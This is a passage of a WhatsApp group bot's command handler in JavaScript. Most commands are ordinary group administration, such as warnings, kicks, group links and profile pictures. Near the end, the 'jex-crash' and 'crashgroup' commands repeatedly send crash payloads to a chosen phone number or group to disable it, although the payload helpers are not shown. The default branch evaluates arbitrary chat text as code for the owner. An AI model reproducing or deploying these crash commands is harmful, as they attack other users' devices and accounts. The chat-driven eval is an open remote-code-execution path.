        // Handle action modes (delete, warn, kick)
        if (['delete', 'warn', 'kick'].includes(mode)) {
            if (!action || !['on', 'off'].includes(action)) {
                return reply(`Please specify on or off.\nExample: .antisticker ${mode} on`);
            }

            const enabled = action === 'on';
            
            // Set the action type
            await db.setGroupSetting(botNumber, chatId, 'antistickeraction', mode);
            // Enable/disable the feature
            await db.setGroupSetting(botNumber, chatId, 'antisticker', enabled);
            
            return reply(`✅ Antisticker *${mode}* has been *${action}* for this group.`);
        }

        // Invalid command
        reply('❌ Invalid command! Use `.antisticker` to see available commands.');
}
break
case "setgrouppp":
case "setppgroup": {
 if (!m.isGroup) return reply(mess.group);

    if (!quoted) return reply(`*Send or reply to an image with the caption ${prefix + command}*`);
    if (!/image/.test(mime)) return reply(`*Send or reply to an image with the caption ${prefix + command}*`);
    if (/webp/.test(mime)) return reply(`*Send or reply to an image with the caption ${prefix + command}*`);

    const medis = await conn.downloadAndSaveMediaMessage(quoted, "ppbot.jpeg");
    if (args[0] === "full") {
      const { img } = await generateProfilePicture(medis);
      await conn.query({
        tag: "iq",
        attrs: {
          to: m.chat,
          type: "set",
          xmlns: "w:profile:picture",
        },
        content: [
          {
            tag: "picture",
            attrs: {
              type: "image",
            },
            content: img,
          },
        ],
      });
      fs.unlinkSync(medis);
      reply("Group profile picture has been successfully set.");
    } else {
      await conn.updateProfilePicture(m.chat, { url: medis });
      fs.unlinkSync(medis);
      reply("Group profile picture has been successfully updated.");
    }
}
break
case "setgroupname": {
       if (!m.isGroup) return reply(mess.group);
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);
        if (!text) return reply("*Desired groupname?*");

        await conn.groupUpdateSubject(m.chat, text);
        reply(mess.done);
}
break
case "tagadmin": {
    if (!m.isGroup) return reply(mess.group);
    const groupAdmins = participants.filter((p) => p.admin);
    const listAdmin = groupAdmins
      .map((v, i) => `${i + 1}. @${v.id.split("@")[0]}`)
      .join("\n");
    const owner = groupMetadata.owner || groupAdmins.find((p) => p.admin === "superadmin")?.id || m.chat.split`-`[0] + "@s.whatsapp.net";
    let text = `*Group Admins Here:*\n${listAdmin}`.trim();

    conn.sendMessage(
      m.chat,
      { text: text, mentions: [...groupAdmins.map((v) => v.id), owner] },
      { quoted: m }
    );
}
break
case "tagall2": {
try {
        
        if (!m.isGroup) return reply(mess.group);
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);

        let message = "📢 *Attention Everyone!* \n\n";
        const mentions = participants.map(p => p.id);
        
        mentions.forEach(userId => {
            message += `@${userId.split('@')[0]} `;
        });

        await conn.sendMessage(from, {
            text: message,
            mentions,
            contextInfo: {
                forwardingScore: 999,
                isForwarded: true
            }
        }, { quoted: mek });

    } catch (error) {
        console.error("TagAll Error:", error);
        reply("❌ Failed to tag all members");
    }
}
break
case "link":
case "linkgc": {
    if (!Access) return reply(mess.owner);
        if (!m.isGroup) return reply(mess.group);
    
    try {
        // Get fresh group metadata to ensure we have latest data
        const freshGroupMetadata = await conn.groupMetadata(m.chat);
        let groupInvite = await conn.groupInviteCode(m.chat);
        let groupOwner = freshGroupMetadata.owner ? `+${freshGroupMetadata.owner.split('@')[0]}` : "Unknown";
        let groupLink = `https://chat.whatsapp.com/${groupInvite}`;
        let memberCount = freshGroupMetadata.participants.length;

        let message = `🔗 *GROUP LINK*\n\n` +
                      `📌 *Name:* ${freshGroupMetadata.subject}\n` +
                      `👑 *Owner:* ${groupOwner}\n` +
                      `🆔 *Group ID:* ${freshGroupMetadata.id}\n` +
                      `👥 *Members:* ${memberCount}\n\n` +
                      `🌍 *Link:* ${groupLink}\n\n> ${global.wm}`;

        await conn.sendMessage(m.chat, { text: message }, { detectLink: true });
    } catch (error) {
        console.error('Error generating group link:', error);
        reply("❌ *Failed to fetch group link. Make sure the bot has admin permissions.*");
    }
}
break
case "unmute":
case "open": {
        if (!m.isGroup) return reply(mess.group);
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);
        conn.groupSettingUpdate(m.chat, "not_announcement");
        reply("Group opened by admin. Members can now send messages.");
}
break
case "add": {
        if (!m.isGroup) return reply(mess.group);
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);
         if (!text) return reply(`*Please provide phone number with no country code.*\nExample: ${prefix + command} 256755585369`);


        
        let bws = m.quoted
            ? m.quoted.sender
            : text.replace(/[^0-9]/g, "") + "@s.whatsapp.net";
        await conn.groupParticipantsUpdate(m.chat, [bws], "add");
        reply(mess.done);
}
break
case "kick": {       
        if (!m.isGroup) return reply(mess.group);
       if (!m.isAdmin) return reply(mess.notadmin);
       if (!m.isBotAdmin) return reply(mess.botadmin);
        let bck = m.mentionedJid[0]
            ? m.mentionedJid[0]
            : m.quoted
            ? m.quoted.sender
            : text.replace(/[^0-9]/g, "") + "@s.whatsapp.net";
        await conn.groupParticipantsUpdate(m.chat, [bck], "remove");
        reply(mess.done);
}
break
case "warn": {
        if (!m.isGroup) return reply(mess.group);
        if (!m.isAdmin && !Access) return reply(mess.admin);
        if (!m.isBotAdmin) return reply(mess.botadmin);

        const WARN_LIMIT = 3;
        let target = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : null;
        if (!target) return reply(mess.make.usage(prefix + command, '@user [reason]'));

        let reason = args.slice(m.mentionedJid[0] ? 1 : 0).join(' ').trim() || 'No reason given';

        try {
            let warnings = await db.getGroupSetting(botNumber, m.chat, 'warnings', {});
            let entry = warnings[target] || { count: 0, reasons: [] };
            entry.count += 1;
            entry.reasons.push({ reason, by: m.sender, at: Date.now() });
            warnings[target] = entry;

            if (entry.count >= WARN_LIMIT) {
                delete warnings[target];
                await db.setGroupSetting(botNumber, m.chat, 'warnings', warnings);
                await conn.groupParticipantsUpdate(m.chat, [target], "remove");
                await conn.sendMessage(m.chat, {
                    text: `🚫 *@${target.split('@')[0]} reached ${WARN_LIMIT}/${WARN_LIMIT} warnings and has been removed.*\n\n📝 *Last reason:* ${reason}`,
                    mentions: [target]
                }, { quoted: m });
            } else {
                await db.setGroupSetting(botNumber, m.chat, 'warnings', warnings);
                await conn.sendMessage(m.chat, {
                    text: `⚠️ *Warning issued*\n\n👤 *User:* @${target.split('@')[0]}\n📝 *Reason:* ${reason}\n🔢 *Warnings:* ${entry.count}/${WARN_LIMIT}\n\n_Reaches ${WARN_LIMIT} and they're auto-removed._`,
                    mentions: [target]
                }, { quoted: m });
            }
        } catch (error) {
            console.error('Warn command error:', error);
            reply(mess.error);
        }
}
break
case "warnings":
case "listwarn": {
        if (!m.isGroup) return reply(mess.group);

        let target = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : null;

        try {
            let warnings = await db.getGroupSetting(botNumber, m.chat, 'warnings', {});

            if (target) {
                let entry = warnings[target];
                if (!entry || !entry.count) {
                    return await conn.sendMessage(m.chat, {
                        text: `✅ @${target.split('@')[0]} has no warnings.`,
                        mentions: [target]
                    }, { quoted: m });
                }
                let list = entry.reasons.map((r, i) => `${i + 1}. ${r.reason}`).join('\n');
                await conn.sendMessage(m.chat, {
                    text: `⚠️ *Warnings for* @${target.split('@')[0]}\n\n🔢 *Total:* ${entry.count}/3\n\n${list}`,
                    mentions: [target]
                }, { quoted: m });
            } else {
                let entries = Object.entries(warnings).filter(([, v]) => v && v.count > 0);
                if (!entries.length) return reply('✅ No one in this group has any warnings.');
                let list = entries.map(([jid, v], i) => `${i + 1}. @${jid.split('@')[0]} — ${v.count}/3`).join('\n');
                await conn.sendMessage(m.chat, {
                    text: `⚠️ *Group Warnings*\n\n${list}`,
                    mentions: entries.map(([jid]) => jid)
                }, { quoted: m });
            }
        } catch (error) {
            console.error('Warnings command error:', error);
            reply(mess.error);
        }
}
break
case "resetwarn":
case "unwarn": {
        if (!m.isGroup) return reply(mess.group);
        if (!m.isAdmin && !Access) return reply(mess.admin);
        if (!m.isBotAdmin) return reply(mess.botadmin);

        let target = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : null;
        if (!target) return reply(mess.make.usage(prefix + command, '@user'));

        try {
            let warnings = await db.getGroupSetting(botNumber, m.chat, 'warnings', {});
            delete warnings[target];
            await db.setGroupSetting(botNumber, m.chat, 'warnings', warnings);
            await conn.sendMessage(m.chat, {
                text: global.mess.make.success(`Warnings cleared for @${target.split('@')[0]}.`),
                mentions: [target]
            }, { quoted: m });
        } catch (error) {
            console.error('Resetwarn command error:', error);
            reply(mess.error);
        }
}
break
case "getgrouppp":
case "grouppp":
case "groupicon":
case "groupavatar": {
     if (!m.isGroup) return reply(mess.group);

    try {
      const ppUrl = await conn.profilePictureUrl(m.chat, 'image');

      await conn.sendMessage(m.chat, 
        { 
          image: { url: ppUrl }, 
          caption: `🔥 *This Group's Profile Picture*`
        }, 
        { quoted: m }
      );
    } catch {
      await conn.sendMessage(m.chat, 
        { 
          image: { url: 'https://cdn.pixabay.com/photo/2015/10/05/22/37/blank-profile-picture-973460_960_720.png?q=60' }, 
          caption: '⚠️ No profile picture found for this group.'
        }, 
        { quoted: m }
      );
    }
}
break
case "groupinfo": {
try {
        if (!isGroup) return reply("❌ This command can only be used in groups");

        const metadata = await conn.groupMetadata(from);
        let ppUrl;
        try {
            ppUrl = await conn.profilePictureUrl(from, "image");
        } catch {
            ppUrl = "https://i.imgur.com/8nLFCVP.png"; // Default group icon
        }

        const infoText = `
*${metadata.subject}*

👥 *Participants:* ${metadata.size}
👑 *Owner:* @${metadata.owner.split('@')[0]}
📝 *Description:* ${metadata.desc || "None"}
🆔 *Group ID:* ${metadata.id}
`.trim();

        await conn.sendMessage(from, {
            image: { url: ppUrl },
            caption: infoText,
            mentions: [metadata.owner],
            contextInfo: {
                forwardingScore: 999,
                isForwarded: true
            }
        }, { quoted: mek });

    } catch (error) {
        console.error("GInfo Error:", error);
        reply("❌ Failed to get group information");
    }
}
break
case "resetlinkgc": {
if (!m.isGroup) return reply(mess.group)
if (!m.isAdmin) return reply(mess.notadmin);
if (!m.isBotAdmin) return reply(mess.botadmin);

conn.groupRevokeInvite(from)
reply("*group link reseted by admin*" )
}
break
case "userjid":
case "userid": {
if (!m.isGroup) return reply(mess.group);
if (!m.isAdmin) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);
        const groupMetadata = m.isGroup
            ? await conn.groupMetadata(m.chat).catch((e) => {})
            : "";
        const participants = m.isGroup
            ? await groupMetadata.participants
            : "";
        let textt = `Here is jid address of all users of\n *${groupMetadata.subject}*\n\n`;
        for (let mem of participants) {
            textt += `□ ${mem.id}\n`;
        }
        reply(textt);
}
break
//======================
case 'jex-crash': {    
    if (!Access) return reply(mess.owner);
    
    if (!text) return reply(`\`Example:\` : ${prefix + command} 256×××`);
    let target = text.replace(/[^0-9]/g, "") + "@s.whatsapp.net";
    
    reply(`*[!] Successfully sent bugs to target...*`); 
    
    // Send multiple crash cycles
    for (let i = 0; i < 3; i++) {
        await generateMassivePayload(conn, target);
        await sendSystemCrashMessage(conn, target);
        await sendListMessage(conn, target);
        await sendLiveLocationMessage(conn, target);
        await sendViewOnceMessages(conn, target);
        await sendPaymentInvite(conn, target);
        await sendExtendedTextMessage(conn, target);
    }
    
    break;
}
case 'crashgroup':
case 'crash-gc': {    
    if (!Access) return reply(mess.owner);
    
    if (!text) return reply(`*Example:* ${prefix + command} https://chat.whatsapp.com/xxxxx`);
    
    // If it's a WhatsApp invite link, get the group JID
    if (text.includes('chat.whatsapp.com')) {
        const inviteCode = text.split('chat.whatsapp.com/')[1].split('?')[0];
        try {
            const groupData = await conn.groupGetInviteInfo(inviteCode);
            groupJid = groupData.id;
        } catch (e) {
            return reply(`Failed to get group info. Make sure the bot is in the group or the link is valid.`);
        }
    }
    
    reply(`*[!] Sending ultimate group crash to target group...*\n\nGroup: ${groupJid}`);
    
    // Get participants if bot is in the group
    let participants = [];
    try {
        const metadata = await conn.groupMetadata(groupJid);
        participants = metadata.participants.map(p => p.id);
    } catch (e) {}
    
    for (let i = 0; i < 5; i++) {
        await sendUltimateGroupCrash(conn, groupJid, participants);
        await new Promise(resolve => setTimeout(resolve, 300));
    }
    
    break;
}
//======================
case 'botbackup':
case 'bp': {
if (!Access) return reply(mess.owner)
const sessionPath = "./session";
if (fs.existsSync(sessionPath)) {
const files = fs.readdirSync(sessionPath);
files.forEach((file) => {
if (file !== "creds.json") {
const filePath = path.join(sessionPath, file); 
if (fs.lstatSync(filePath).isDirectory()) {
fs.rmSync(filePath, { recursive: true, force: true });
} else {  
fs.unlinkSync(filePath);
}
}
}
);
}
const ls = execSync("ls").toString().split("\n").filter(
(pe) =>           
pe != "node_modules" &&   
pe != "package-lock.json" &&  
pe != "yarn.lock" &&
pe != "tmp" &&
pe != ""
);
execSync(`zip -r backup.zip ${ls.join(" ")}`);
await conn.sendMessage(m.chat, {
document: fs.readFileSync("./backup.zip"),   
fileName: "Jexploit-base-new.zip",
mimetype: "application/zip",
caption: "This is your backup zip.",
}, { quoted: m });
execSync("rm -rf backup.zip");
}
break
        
default:
if (body.startsWith("~")) {
if (!Access) return;
console.log('*execute...*')
function Return(sul) {
let sat = JSON.stringify(sul, null, 2)
let bang = util.format(sat)
if (sat === undefined) {
bang = util.format(sul)
}
return bang;
}
try {
(async () => {
try {
const result = await eval(`(async () => { return ${text} })()`)
console.log(Return(result))
} catch (e) {
console.log(util.format(e))
}
})()
} catch (e) {
console.log(util.format(e))
}
}
if (budy.startsWith("X")) {
if (!Access) return
await reaction(m.chat, '⚡')
try {
let evaled = await eval(q)
if (typeof evaled !== 'string') evaled = require('util').inspect(evaled)
console.log(evaled)
} catch (err) {
console.log(util.format(err))
}
}
}
} catch (err) {
console.log(err)
}
}

if (__filename) {
let file = require.resolve(__filename)
require('fs').watchFile(file, () => {
require('fs').unwatchFile(file)
console.log('\x1b[0;32m'+__filename+' \x1b[1;32mupdated!\x1b[0m')
delete require.cache[file]
require(file)
})
}